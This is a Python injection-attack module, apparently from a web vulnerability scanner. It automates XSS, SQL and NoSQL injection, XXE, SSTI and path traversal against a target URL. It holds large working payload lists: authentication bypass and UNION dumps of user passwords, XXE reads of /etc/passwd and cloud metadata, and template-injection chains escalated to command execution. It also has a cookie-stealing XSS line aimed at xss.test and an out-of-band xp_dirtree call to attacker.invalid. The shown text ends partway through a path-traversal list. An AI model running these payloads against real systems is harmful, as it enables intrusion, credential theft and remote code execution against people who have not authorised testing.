#!/usr/bin/env python3
"""
injection.py - Injection Attack Module

Covers:
- XSS (Reflected, Stored, DOM, Blind)
- SQL Injection (Error-based, Boolean-blind, Time-based, UNION)
- XXE (Classic, Blind OOB, via file upload SVG/XLSX)
- SSTI (Jinja2, Twig, Freemarker, Mako, Smarty detection + RCE)
- Path Traversal / LFI (encoded variants, null byte)
- CRLF Injection (header injection via redirect params)
- Open Redirect
- Host Header Injection (password reset poisoning)
"""

import requests
import base64
import uuid
import re
import json
import sys
import time
from urllib.parse import urljoin, urlencode, quote, urlparse, parse_qs
from typing import List, Dict, Optional
from concurrent.futures import ThreadPoolExecutor, as_completed

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings()

FINDINGS = []

def finding(severity, title, url, payload, evidence=""):
    f = {"module": "injection", "severity": severity, "title": title,
         "url": url, "payload": payload[:200], "evidence": evidence[:500]}
    FINDINGS.append(f)
    color = {"CRITICAL": "\033[1;31m", "HIGH": "\033[0;31m",
             "MEDIUM": "\033[0;33m", "LOW": "\033[0;34m"}.get(severity, "")
    print(f"{color}[{severity}]\033[0m {title}")
    print(f"   {url}")
    if evidence:
        print(f"   Evidence: {evidence[:150]}")


def _with_param(url: str, name: str, value: str) -> str:
    """Return url with query parameter `name` set to `value`.

    Replaces an existing parameter instead of appending a duplicate, which
    keeps the server-side parser from choosing whichever copy it prefers.
    """
    from urllib.parse import urlsplit, urlunsplit, parse_qsl, urlencode
    parts = urlsplit(url)
    pairs = parse_qsl(parts.query, keep_blank_values=True)
    out, found = [], False
    for k, v in pairs:
        if k == name:
            out.append((k, value)); found = True
        else:
            out.append((k, v))
    if not found:
        out.append((name, value))
    return urlunsplit(parts._replace(query=urlencode(out)))


# ─────────────────────────────────────────────────────────
# Parameter Discovery
# ─────────────────────────────────────────────────────────

def discover_params(url: str, session: requests.Session) -> List[Dict]:
    """Extract GET/POST parameters and form fields from a page."""
    params = []
    try:
        r = session.get(url, verify=False, timeout=10)

        # GET params from URL
        qs = parse_qs(urlparse(url).query)
        for k in qs:
            params.append({"type": "get", "name": k, "original": qs[k][0]})

        # Form fields
        forms = re.findall(
            r'<form[^>]*>(.*?)</form>', r.text, re.DOTALL | re.IGNORECASE)
        for form in forms:
            inputs = re.findall(
                r'<input[^>]+name=["\']([^"\']+)["\']', form, re.IGNORECASE)
            for inp in inputs:
                params.append({"type": "post", "name": inp, "original": "test"})

        # JSON body keys from API responses
        try:
            data = r.json()
            if isinstance(data, dict):
                for k in list(data.keys())[:20]:
                    params.append({"type": "json", "name": k, "original": str(data[k])})
        except Exception:
            pass
    except Exception:
        pass
    return params


# ─────────────────────────────────────────────────────────
# XSS
# ─────────────────────────────────────────────────────────

XSS_PAYLOADS = [
    '<script>alert(1)</script>',
    '"><script>alert(1)</script>',
    "'><script>alert(1)</script>",
    '<svg onload=alert(1)>',
    '"><svg onload=alert(1)>',
    '<img src=x onerror=alert(1)>',
    'javascript:alert(1)',
    '"><img src=x onerror=alert(1)>',
    '<body onload=alert(1)>',
    '{{7*7}}',         # Also catches SSTI
    '${7*7}',
    '<script>fetch("https://xss.test/"+document.cookie)</script>',
    '";alert(1)//',
    "';alert(1)//",
    '<details open ontoggle=alert(1)>',
    '<iframe src="javascript:alert(1)">',
]

XSS_PAYLOADS += [
    # Curated from PayloadsAllTheThings (MIT): common evasion/polyglots.
    "<scr<script>ipt>alert('XSS')</scr<script>ipt>",
    '"><script>alert(String.fromCharCode(88,83,83))</script>',
    "<script>\u0061lert('22')</script>",
    "<img src=x onerror=alert('XSS')//",
    "<img src=x oneonerrorrror=alert(1)>",
    "<img src=x:alert(alt) onerror=eval(src) alt=xss>",
    "<svg onload=alert(1)//",
    '<iframe srcdoc="<script>alert(1)</script>">',
    '<object data="javascript:alert(1)">',
    '<a href="javascript:alert(1)">x</a>',
    '"><svg/onload=alert(1)>',
    "'><svg/onload=alert(1)>",
    '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>',
    '<details open ontoggle=alert(1)>',
    '<video><source onerror=alert(1)>',
]

# Modern contexts and mutation-XSS candidates. These are prepended so the
# bounded scan still exercises them on targets where the classic list is long.
XSS_MODERN_PAYLOADS = [
    '<input autofocus onfocus=alert(1)>',
    '<select autofocus onfocus=alert(1)>',
    '<textarea autofocus onfocus=alert(1)>',
    '<video><source onerror=alert(1)>',
    '<audio><source onerror=alert(1)>',
    '<svg><animate onbegin=alert(1) attributeName=x dur=1s>',
    '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>',
    '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
    '<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;">',
    '<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">',
    '<a href="java\tscript:alert(1)">x</a>',
    '{{constructor.constructor(\'alert(1)\')()}}',
    '{{$eval.constructor(\'alert(1)\')()}}',
]
XSS_PAYLOADS = XSS_MODERN_PAYLOADS + XSS_PAYLOADS

def test_xss(url: str, session: requests.Session, params: List[Dict]):
    """Test for reflected XSS in all discovered parameters."""
    for param in params:
        for payload in XSS_PAYLOADS[:28]:  # bounded: modern + classic
            try:
                if param["type"] == "get":
                    test_url = _with_param(url, param["name"], payload)
                    r = session.get(test_url, verify=False, timeout=8)
                    # Check if payload appears unescaped in response
                    raw_in_body = payload in r.text
                    encoded = quote(payload) in r.text or payload.replace("<", "&lt;") not in r.text
                    if raw_in_body:
                        finding("HIGH", f"Reflected XSS: {param['name']}",
                                test_url, payload, r.text[max(0, r.text.find(payload)-50):
                                                          r.text.find(payload)+100])
                        break

                elif param["type"] == "post":
                    r = session.post(url, data={param["name"]: payload},
                                     verify=False, timeout=8)
                    if payload in r.text:
                        finding("HIGH", f"Reflected XSS (POST): {param['name']}",
                                url, payload, r.text[max(0, r.text.find(payload)-50):
                                                     r.text.find(payload)+100])
                        break

                elif param["type"] == "json":
                    r = session.post(url, json={param["name"]: payload},
                                     headers={"Content-Type": "application/json"},
                                     verify=False, timeout=8)
                    if payload in r.text:
                        finding("HIGH", f"Reflected XSS (JSON): {param['name']}",
                                url, payload, r.text[:200])
                        break
            except Exception:
                pass


# ─────────────────────────────────────────────────────────
# SQL Injection
# ─────────────────────────────────────────────────────────

SQLI_ERROR_PATTERNS = [
    r"SQL syntax.*MySQL",
    r"You have an error in your SQL syntax",
    r"MariaDB server version",
    r"check the manual that corresponds to your (MySQL|MariaDB)",
    r"Warning.*mysql_.*",
    r"valid MySQL result",
    r"MySqlClient\.",
    r"PostgreSQL.*ERROR",
    r"Warning.*pg_.*",
    r"valid PostgreSQL result",
    r"Npgsql\.",
    r"Driver.*SQL[\-_ ]*Server",
    r"OLE DB.*SQL Server",
    r"SQLServer JDBC Driver",
    r"SqlException",
    r"ORA-\d{5}",
    r"Oracle error",
    r"SQLite/JDBCDriver",
    r"SQLite\.Exception",
    r"System\.Data\.SQLite\.SQLiteException",
    r"SQLITE_ERROR",
    r"Microsoft OLE DB Provider for ODBC Drivers",
    r"ODBC SQL Server Driver",
    r"Unclosed quotation mark",
    r"Incorrect syntax near",
    r"syntax error.*at or near",
    r"quoted string not properly terminated",
    r"unterminated quoted string",
    r"SQLSTATE\[",
    r"MongoError",
    r"E11000 duplicate key",
    r"Cast to ObjectId failed",
    r"json parse error",
]

SQLI_PAYLOADS = [
    # Error-based
    ("'", "single_quote"),
    ('"', "double_quote"),
    ("'--", "comment"),
    ("' OR '1'='1", "or_tautology"),
    ("' OR 1=1--", "or_true"),
    ("1' ORDER BY 1--", "order_by"),
    ("1' ORDER BY 100--", "order_by_oob"),
    ("' UNION SELECT NULL--", "union"),
    ("' UNION SELECT NULL,NULL--", "union2"),
    # Time-based
    ("'; WAITFOR DELAY '0:0:5'--", "mssql_sleep"),
    ("' AND SLEEP(5)--", "mysql_sleep"),
    ("'; SELECT pg_sleep(5)--", "pg_sleep"),
    ("1 AND 1=1", "bool_true"),
    ("1 AND 1=2", "bool_false"),
    # Boolean / DB-specific
    ("' OR 1=1-- -", "or_true_dash"),
    ("' OR '1'='1'-- -", "or_quoted_dash"),
    ("' AND 1=1-- -", "and_true_dash"),
    ("' AND 1=2-- -", "and_false_dash"),
    ("' AND 1=1#", "and_true_hash"),
    ("' AND 1=2#", "and_false_hash"),
    ("'/**/OR/**/1=1--", "comment_or"),
    ("'%20OR%201=1--", "space_encoded"),
    ("' oR 1=1--", "case_mix"),
    ("' UnIoN SeLeCt NULL--", "union_case"),
    ("' UNION ALL SELECT NULL,NULL--", "union_all"),
    ("' AND extractvalue(1,concat(0x7e,version()))--", "mysql_extract"),
    ("' AND updatexml(1,concat(0x7e,version()),1)--", "mysql_updatexml"),
    ("' AND 1=CAST((SELECT version()) AS int)--", "pg_cast"),
    ("'||pg_sleep(3)||'", "pg_concat_sleep"),
    ("' AND (SELECT 1 FROM (SELECT SLEEP(3))a)--", "mysql_subselect_sleep"),
    ("';SELECT pg_sleep(3)--", "pg_sleep_semicolon"),
    # NoSQL
    ('{"$gt":""}', "nosql_gt"),
    ('{"$ne":null}', "nosql_ne"),
    ("' || '1'=='1", "nosql_or"),
    ("';return true;var x='", "nosql_js"),
]

def _probe_value(session, url, param, value, timeout=12):
    """Send one value for a parameter and return the response."""
    if param["type"] == "get":
        return session.get(_with_param(url, param["name"], value),
                           verify=False, timeout=timeout)
    if param["type"] == "json":
        return session.post(url, json={param["name"]: value},
                            verify=False, timeout=timeout)
    return session.post(url, data={param["name"]: value},
                        verify=False, timeout=timeout)


def test_sqli_boolean(url: str, session: requests.Session, param: Dict):
    """Boolean-based blind detection: a true/false pair must diverge.

    The nonce prefix guarantees the baseline row set is empty, so a size or
    content difference can only come from the injected predicate.
    """
    nonce = "zx" + uuid.uuid4().hex[:8]
    pairs = [
        (f"{nonce}' OR 1=1 OR '", f"{nonce}' OR 1=2 OR '"),
        (f"{nonce}' OR 'a'='a", f"{nonce}' OR 'a'='b"),
    ]
    for true_v, false_v in pairs:
        try:
            t = _probe_value(session, url, param, true_v)
            f = _probe_value(session, url, param, false_v)
        except Exception:
            continue
        if t.status_code >= 500 or f.status_code >= 500:
            continue
        # Require a substantial structural difference, not a timestamp/nonce echo.
        lt, lf = len(t.text), len(f.text)
        if lt < 200 or lf < 40:
            continue
        if lt > lf * 3 and (set(t.text) - set(f.text)):
            finding("HIGH", f"SQL Injection (boolean-blind): {param['name']}",
                    _with_param(url, param["name"], true_v), true_v,
                    f"true={lt}B false={lf}B; pair={false_v!r}")
            return True
    return False


SQLI_PAYLOADS += [
    # Curated from PayloadsAllTheThings (MIT): auth bypass / UNION / error.
    ("admin'--", "auth_admin_dash"),
    ("admin' AND 1=0 UNION ALL SELECT 'admin', '161ebd7d45089b3446ee4e0d86dbcf92'--", "auth_md5_union"),
    ("1' UNION SELECT username, password FROM users --", "union_users"),
    ("' AND 1=0 UNION ALL SELECT NULL,NULL--", "union_all_null"),
    ("1' ORDER BY 1-- -", "order_by_1"),
    ("1' ORDER BY 100-- -", "order_by_100"),
    ("' AND @@version--", "mysql_version"),
    ("' AND 1=CAST((SELECT version()) AS numeric)--", "pg_version_cast"),
    ("' OR SLEEP(5)-- -", "mysql_sleep_dash"),
    ("'; SELECT pg_sleep(5)--", "pg_sleep_dash"),
    ("' AND 1=CONVERT(int,@@version)--", "mssql_convert"),
    ("' UNION SELECT sqlite_version()--", "sqlite_version"),
    ('" OR 1=1--', "double_or_true"),
    ("') OR 1=1--", "paren_or_true"),
    ("'||(SELECT 1)||'", "concat_probe"),
    # DB-specific error/time/union probes.
    ("' AND 1=dbms_pipe.receive_message(('a'),3)--", "oracle_pipe_sleep"),
    ("' AND 1=randomblob(1000000)--", "sqlite_randomblob"),
    ("' AND 1=(SELECT count(*) FROM generate_series(1,3))--", "pg_series"),
    ("' AND GTID_SUBSET(CONCAT(0x7e,version()),0)--", "mysql_gtid"),
    ("' AND JSON_KEYS((SELECT CONVERT((SELECT version()) USING utf8)))--", "mysql_json"),
    ("' PROCEDURE ANALYSE(EXTRACTVALUE(1,CONCAT(0x7e,version())),1)--", "mysql_analyse"),
    ("'; EXEC master..xp_dirtree '\\\\attacker.invalid\\share'--", "mssql_dirtree_oob"),
    # WAF/parser encodings.
    ("'/*!50000OR*/1=1--", "waf_mysql_version_comment"),
    ("'%0aOR%0a1=1--", "waf_newline_or"),
    ("'%09OR%091=1--", "waf_tab_or"),
    ("' UNION%0aSELECT NULL--", "waf_union_newline"),
    ("'%55NION%20SELECT NULL--", "waf_union_encoded"),
    ("' oR/**/1=1--", "waf_case_comment"),
    ("%2527%2520OR%25201%253D1--", "waf_double_url_or"),
    ("%2527%2520UNION%2520SELECT%2520NULL--", "waf_double_url_union"),
    ("%25%32%37%25%32%30OR%25%32%30%31%25%33%44%25%33%31--", "waf_full_double_url"),
    # NoSQL operators.
    ('{"$where":"sleep(3000)"}', "nosql_where_sleep"),
    ('{"$regex":".*"}', "nosql_regex"),
    ('{"$expr":{"$eq":[1,1]}}', "nosql_expr"),
    ('{"$function":{"body":"return 1"}}', "nosql_function"),
    ('{"$or":[{},{"a":1}]}', "nosql_or"),
    ('{"username":{"$ne":""}}', "nosql_auth_bypass"),
]

SQLI_HEADERS = ["X-Forwarded-For", "X-Real-IP", "User-Agent", "Referer",
                "X-Forwarded-Host", "CF-Connecting-IP", "True-Client-IP",
                "X-Client-IP", "X-Remote-IP", "X-Originating-IP",
                "X-Forwarded-Prefix"]


def test_sqli_entrypoints(url: str, session: requests.Session):
    """Test headers, cookies and path segments as SQLi entry points."""
    payloads = ["'", "' OR 1=1-- -", "' AND 1=2-- -",
                "' AND SLEEP(3)-- -", "'||pg_sleep(3)||'"]
    try:
        baseline = session.get(url, verify=False, timeout=10)
        base_len = len(baseline.text or "")
    except Exception:  # noqa: BLE001
        return

    for header in SQLI_HEADERS:
        for payload in payloads:
            try:
                r = session.get(url, headers={header: payload},
                                verify=False, timeout=10)
            except Exception:  # noqa: BLE001
                continue
            for pattern in SQLI_ERROR_PATTERNS:
                if re.search(pattern, r.text or "", re.IGNORECASE):
                    finding("HIGH", f"SQL Injection via header {header}",
                            url, payload, f"Pattern: {pattern} | {(r.text or '')[:250]}")
                    break

    try:
        cookie_names = [c.name for c in session.cookies]
    except Exception:  # noqa: BLE001
        cookie_names = []
    for name in cookie_names[:5]:
        for payload in payloads[:3]:
            try:
                r = session.get(url, headers={"Cookie": f"{name}={payload}"},
                                verify=False, timeout=10)
            except Exception:  # noqa: BLE001
                continue
            for pattern in SQLI_ERROR_PATTERNS:
                if re.search(pattern, r.text or "", re.IGNORECASE):
                    finding("HIGH", f"SQL Injection via cookie {name}",
                            url, payload, f"Pattern: {pattern}")
                    break

    # Numeric path segment: append quote variants and look for DB errors.
    from urllib.parse import urlparse, urlunparse
    parsed = urlparse(url)
    segs = parsed.path.split("/")
    idx = next((i for i, x in enumerate(segs) if x.isdigit()), None)
    if idx is not None:
        for suffix in ["'", "'--", "%27", "'||pg_sleep(3)||'"]:
            inj = list(segs)
            inj[idx] = inj[idx] + suffix
            test_url = urlunparse(parsed._replace(path="/".join(inj)))
            try:
                r = session.get(test_url, verify=False, timeout=10)
            except Exception:  # noqa: BLE001
                continue
            for pattern in SQLI_ERROR_PATTERNS:
                if re.search(pattern, r.text or "", re.IGNORECASE):
                    finding("HIGH", "SQL Injection via path segment", test_url,
                            suffix, f"Pattern: {pattern}")
                    break


def test_sqli(url: str, session: requests.Session, params: List[Dict]):
    """Test for SQL injection via error detection, boolean and time-based."""
    for param in params:
        errors = []          # payload labels that produced a DB error
        first_evidence = ""
        reported_time = False

        for payload, label in SQLI_PAYLOADS:
            try:
                start = time.time()
                r = _probe_value(session, url, param, payload)
                elapsed = time.time() - start

                # Error-based detection — collect, emit once per parameter.
                for pattern in SQLI_ERROR_PATTERNS:
                    if re.search(pattern, r.text, re.IGNORECASE):
                        errors.append(label)
                        if not first_evidence:
                            first_evidence = f"Pattern: {pattern} | {r.text[:300]}"
                        break

                # Time-based detection (sleep payloads)
                if ("sleep" in label.lower() or "delay" in label.lower()) and elapsed > 4.5:
                    if not reported_time:
                        finding("HIGH", f"SQL Injection (time-based): {param['name']}",
                                url, payload, f"Response took {elapsed:.1f}s")
                        reported_time = True

            except requests.Timeout:
                if "sleep" in label.lower() or "delay" in label.lower():
                    if not reported_time:
                        finding("HIGH", f"SQL Injection (time-based, timeout): {param['name']}",
                                url, payload, "Request timed out — sleep may have fired")
                        reported_time = True
            except Exception:
                pass

        if errors:
            finding("CRITICAL", f"SQL Injection (error-based): {param['name']}",
                    _with_param(url, param["name"], "'"),
                    "'", f"{len(errors)}/{len(SQLI_PAYLOADS)} payloads triggered DB errors: "
                         f"{', '.join(errors[:8])} | {first_evidence}")
        elif not reported_time:
            test_sqli_boolean(url, session, param)


# ─────────────────────────────────────────────────────────
# XXE
# ─────────────────────────────────────────────────────────

PASSWD_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_-]*:[^:]*:\d+:\d+:", re.M)
HOSTS_RE = re.compile(r"^\s*127\.0\.0\.1\s+localhost\b", re.M)

XXE_PAYLOADS = [
    # Classic read /etc/passwd
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
     '<foo>&xxe;</foo>', "classic_lfi"),

    # /etc/hosts
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hosts">]>'
     '<foo>&xxe;</foo>', "hosts_lfi"),

    # Windows path
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///C:/Windows/System32/drivers/etc/hosts">]>'
     '<foo>&xxe;</foo>', "win_hosts"),

    # SSRF via XXE
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>'
     '<foo>&xxe;</foo>', "ssrf_metadata"),

    # Billion laughs DoS
    ('<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;">]>'
     '<lolz>&lol2;</lolz>', "billion_laughs"),

    # XInclude (bypass external entity controls)
    ('<foo xmlns:xi="http://www.w3.org/2001/XInclude">'
     '<xi:include parse="text" href="file:///etc/passwd"/></foo>', "xinclude"),

    # External DTD (OOB exfiltration / callback).
    ('<?xml version="1.0"?><!DOCTYPE foo ['
     '<!ENTITY % xxe SYSTEM "http://OOB_DOMAIN/evil.dtd">%xxe;]>'
     '<foo>test</foo>', "external_dtd_oob"),

    # Error-based exfiltration: parse error embeds the file content.
    ('<?xml version="1.0"?><!DOCTYPE foo ['
     '<!ENTITY % file SYSTEM "file:///etc/passwd">'
     '<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM '
     '\'file:///nonexistent/%file;\'>">%eval;%error;]>'
     '<foo>x</foo>', "error_based_lfi"),
]

def test_xxe(url: str, session: requests.Session, oob=None):
    """Test XML-accepting endpoints for XXE."""
    xml_content_types = [
        "application/xml",
        "text/xml",
        "application/xhtml+xml",
    ]

    for ctype in xml_content_types:
        for payload, label in XXE_PAYLOADS[:8]:
            try:
                r = session.post(url, data=payload,
                                 headers={"Content-Type": ctype},
                                 verify=False, timeout=10)
                body = r.text

                # Check for the actual /etc/passwd shape, not a bare "root:".
                if PASSWD_RE.search(body) or "root:x:0:0:" in body:
                    finding("CRITICAL", f"XXE LFI ({label}): /etc/passwd read",
                            url, payload[:100], body[:300])
                # Check for the /etc/hosts line shape.
                elif HOSTS_RE.search(body):
                    finding("HIGH", f"XXE LFI ({label}): /etc/hosts read",
                            url, payload[:100], body[:200])
                # Metadata leak via XXE SSRF
                elif "ami-id" in body or "instance-id" in body:
                    finding("CRITICAL", f"XXE SSRF ({label}): AWS metadata",
                            url, payload[:100], body[:300])
                # Error messages that indicate XML parsing
                elif r.status_code == 500 and any(x in body.lower() for x in
                                                   ["xml", "parse", "entity", "dtd"]):
                    finding("MEDIUM", f"XXE: XML parser error (potential vector) [{label}]",
                            url, payload[:100], body[:200])
            except Exception:
                pass

    if oob is not None:
        token = oob.token("xxe")
        payload = ('<?xml version="1.0"?><!DOCTYPE foo ['
                   f'<!ENTITY xxe SYSTEM "{oob.url(token)}">]>'
                   '<foo>&xxe;</foo>')
        dtd_token = oob.token("xxe-dtd")
        dtd_ref = (oob.dtd_url(dtd_token) if hasattr(oob, "dtd_url")
                   else oob.url(dtd_token))
        dtd_payload = ('<?xml version="1.0"?><!DOCTYPE foo ['
                       f'<!ENTITY % xxe SYSTEM "{dtd_ref}">%xxe;]>'
                       '<foo>test</foo>')
        for ctype in xml_content_types:
            for item in (payload, dtd_payload):
                try:
                    session.post(url, data=item,
                                 headers={"Content-Type": ctype},
                                 verify=False, timeout=10)
                except Exception:  # noqa: BLE001
                    pass
        for probe_token, label in ((token, "external entity"),
                                   (dtd_token, "external DTD")):
            hit = oob.wait(probe_token, timeout=10)
            if hit:
                blob = (json.dumps(oob.interactions())
                        if hasattr(oob, "interactions") else json.dumps(hit))
                exfil = f"leak?{probe_token}" in blob
                suffix = " with data exfiltration" if exfil else ""
                finding("CRITICAL",
                        f"Blind XXE confirmed via OOB ({label}{suffix})",
                        url, dtd_payload[:100], json.dumps(hit)[:400])


def test_xxe_svg_upload(url: str, session: requests.Session, oob=None):
    """Test SVG file upload for XXE."""
    svg_xxe = '''<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg width="100" height="100" xmlns="http://www.w3.org/2000/svg">
  <text y="20">&xxe;</text>
</svg>'''

    try:
        files = {"file": ("test.svg", svg_xxe, "image/svg+xml")}
        r = session.post(url, files=files, verify=False, timeout=10)
        if "root:" in r.text or "/bin/" in r.text:
            finding("CRITICAL", "XXE via SVG upload",
                    url, "SVG with XXE payload", r.text[:300])
    except Exception:
        pass

    if oob is not None:
        token = oob.token("svg-xxe")
        payload = ('<?xml version="1.0"?><!DOCTYPE svg ['
                   f'<!ENTITY xxe SYSTEM "{oob.url(token)}">]>'
                   '<svg xmlns="http://www.w3.org/2000/svg">&xxe;</svg>')
        try:
            session.post(url, files={"file": ("x.svg", payload, "image/svg+xml")},
                         verify=False, timeout=10)
        except Exception:  # noqa: BLE001
            pass
        hit = oob.wait(token, timeout=10)
        if hit:
            finding("CRITICAL", "SVG XXE confirmed via OOB", url,
                    "SVG external entity", json.dumps(hit)[:400])


# ─────────────────────────────────────────────────────────
# SSTI
# ─────────────────────────────────────────────────────────

SSTI_DETECTION = [
    # (payload, expected_result, engine_hint). The expected value is a
    # non-obvious derived marker so ordinary page content cannot satisfy it.
    ("{{7331*7}}", "51317", "Jinja2/Twig"),
    ("{{=7331*7}}", "51317", "doT/Handlebars"),
    ("${7331*7}", "51317", "FreeMarker/Groovy/JSP"),
    ("<%= 7331*7 %>", "51317", "ERB/EJS"),
    ("#{7331*7}", "51317", "Ruby"),
    ("{{7*'7'}}", "7777777", "Jinja2 string multiply"),
    ("${{7331*7}}", "51317", "FreeMarker"),
    ("*{7331*7}", "51317", "Thymeleaf"),
    ("{7331*7}", "51317", "Smarty"),
    ("[[7331*7]]", "51317", "Generic"),
    ("__${7331*7}__::.x", "51317", "Thymeleaf/Spring"),
    ("#set($x=7331*7)$x", "51317", "Velocity"),
    ("@(7331*7)", "51317", "Razor"),
]

SSTI_RCE = {
    "Jinja2": [
        "{{''.__class__.__mro__[1].__subclasses__()}}",
        "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
        "{%import os%}{{os.popen('id').read()}}",
        "{{cycler.__init__.__globals__.os.popen('id').read()}}",
        "{{lipsum.__globals__['os'].popen('id').read()}}",
        "{{joiner.__init__.__globals__.os.popen('id').read()}}",
        "{{namespace.__init__.__globals__.os.popen('id').read()}}",
        "{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('os')|attr('popen')('id')|attr('read')()}}",
    ],
    "Twig": [
        "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}",
        "{{['id']|filter('system')}}",
    ],
    "FreeMarker": [
        '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}',
    ],
    "Mako": [
        "${__import__('os').popen('id').read()}",
    ],
    "Smarty": [
        "{system('id')}",
    ],
    "EJS": [
        "<%= global.process.mainModule.require('child_process').execSync('id') %>",
    ],
    "ERB": [
        "<%= system('id') %>",
        "<%= `id` %>",
        "<%= IO.popen('id').read %>",
    ],
    "Ruby": [
        "#{`id`}",
        "#{system('id')}",
    ],
    "Groovy": [
        "${'id'.execute().text}",
        "${new String('id'.execute().bytes)}",
    ],
    "Thymeleaf": [
        "__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x",
    ],
    "Spring": [
        "${T(java.lang.Runtime).getRuntime().exec('id')}",
    ],
    "Velocity": [
        "#set($x=$class.inspect('java.lang.Runtime'))",
    ],
}

SSTI_ERROR_PROBE = "${{<%[%'\"}}%\\."


def _ssti_probe(url, session, param, payload, raw_body=False):
    if raw_body:
        return session.post(url, data=payload,
                            headers={"Content-Type": "text/plain"},
                            verify=False, timeout=8)
    if param["type"] == "get":
        return session.get(_with_param(url, param["name"], payload),
                           verify=False, timeout=8)
    return session.post(url, data={param["name"]: payload},
                        verify=False, timeout=8)


def _ssti_refine_engine(url, session, param, engine, raw_body=False):
    """Split the generic Jinja2/Twig hint with the string-multiply probe.

    {{7*'7'}} -> 7777777 on Jinja2 (Python string repeat) and 49 on Twig
    (numeric coercion). Any other engine hint is returned unchanged.
    """
    low = engine.lower()
    if "jinja" not in low or "twig" not in low:
        return engine
    try:
        text = _ssti_probe(url, session, param, "{{7*'7'}}", raw_body).text or ""
    except Exception:  # noqa: BLE001
        return engine
    if "7777777" in text:
        return "Jinja2"
    if re.search(r"(?<![\d.])49(?![\d.])", text):
        return "Twig"
    return engine


def _ssti_try_rce(url, session, param, engine, raw_body=False):
    """Escalate a confirmed template injection to command execution."""
    for eng, payloads in SSTI_RCE.items():
        if eng.lower() not in engine.lower():
            continue
        for rce in payloads:
            try:
                rr = _ssti_probe(url, session, param, rce, raw_body)
                m = re.search(r"uid=\d+[^\n<]{0,100}", rr.text or "")
                if m:
                    finding("CRITICAL",
                            f"SSTI RCE ({eng}): command execution confirmed",
                            url, rce, m.group(0))
                    return True
            except Exception:  # noqa: BLE001
                pass
    return False


def test_ssti(url: str, session: requests.Session, params: List[Dict]):
    """Test for Server-Side Template Injection with a baseline guard."""
    for param in params:
        try:
            if param["type"] == "get":
                baseline = session.get(
                    _with_param(url, param["name"], param.get("original", "x")),
                    verify=False, timeout=8)
            else:
                baseline = session.post(
                    url, data={param["name"]: param.get("original", "x")},
                    verify=False, timeout=8)
            baseline_text = baseline.text or ""
        except Exception:  # noqa: BLE001
            baseline_text = ""
        for payload, expected, engine in SSTI_DETECTION:
            try:
                if param["type"] == "get":
                    test_url = _with_param(url, param["name"], payload)
                    r = session.get(test_url, verify=False, timeout=8)
                else:
                    r = session.post(url, data={param["name"]: payload},
                                     verify=False, timeout=8)

                # 49/56/etc. often occur in normal data. Require the marker
                # to be absent from the baseline and the body to change.
                if expected in baseline_text or (r.text or "") == baseline_text:
                    continue
                if expected in r.text:
                    engine = _ssti_refine_engine(url, session, param, engine)
                    finding("CRITICAL", f"SSTI ({engine}): {param['name']}",
                            url if param["type"] != "get" else test_url,
                            payload, f"Response contained '{expected}' — template evaluated")
                    _ssti_try_rce(url, session, param, engine)
                    break
            except Exception:
                pass

        try:
            probe = "${{<%[%'\"}}%\\."
            if param["type"] == "get":
                r = session.get(_with_param(url, param["name"], probe),
                                verify=False, timeout=8)
            else:
                r = session.post(url, data={param["name"]: probe},
                                 verify=False, timeout=8)
            lowered = (r.text or "").lower()
            template_error = any(
                word in lowered for word in
                ("template", "jinja", "twig", "freemarker", "velocity",
                 "thymeleaf", "razor", "handlebars", "unexpected token"))
            sql_error = any(
                re.search(pattern, r.text or "", re.IGNORECASE)
                for pattern in SQLI_ERROR_PATTERNS)
            if r.status_code >= 500 and template_error and not sql_error:
                finding("MEDIUM", f"SSTI parser error (candidate): {param['name']}",
                        url, probe, (r.text or "")[:250])
        except Exception:
            pass


def test_ssti_body(url: str, session: requests.Session):
    """SSTI in a raw request body (text/plain endpoints such as template APIs)."""
    try:
        baseline = session.post(url, data="ssti-baseline",
                                headers={"Content-Type": "text/plain"},
                                verify=False, timeout=8)
        baseline_text = baseline.text or ""
    except Exception:  # noqa: BLE001
        return
    for payload, expected, engine in SSTI_DETECTION:
        try:
            r = session.post(url, data=payload,
                             headers={"Content-Type": "text/plain"},
                             verify=False, timeout=8)
        except Exception:  # noqa: BLE001
            continue
        body = r.text or ""
        if expected in body and expected not in baseline_text \
                and expected not in payload:
            engine = _ssti_refine_engine(url, session, None, engine,
                                         raw_body=True)
            finding("CRITICAL", f"SSTI (body, {engine})", url, payload,
                    f"Response contained '{expected}' — template evaluated: "
                    f"{body[:250]}")
            _ssti_try_rce(url, session, None, engine, raw_body=True)
            return


# ─────────────────────────────────────────────────────────
# Path Traversal / LFI
# ─────────────────────────────────────────────────────────

PATH_TRAVERSAL_PAYLOADS = [
    "../../../etc/passwd",
    "....//....//....//etc/passwd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "..%252f..%252f..%252fetc%252fpasswd",
    "%252e%252e%252f%252e%252e%252fetc%252fpasswd",
    "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
    "../../../etc/passwd%00",
    "../../../etc/passwd%00.jpg",
    "....\\....\\....\\etc\\passwd",
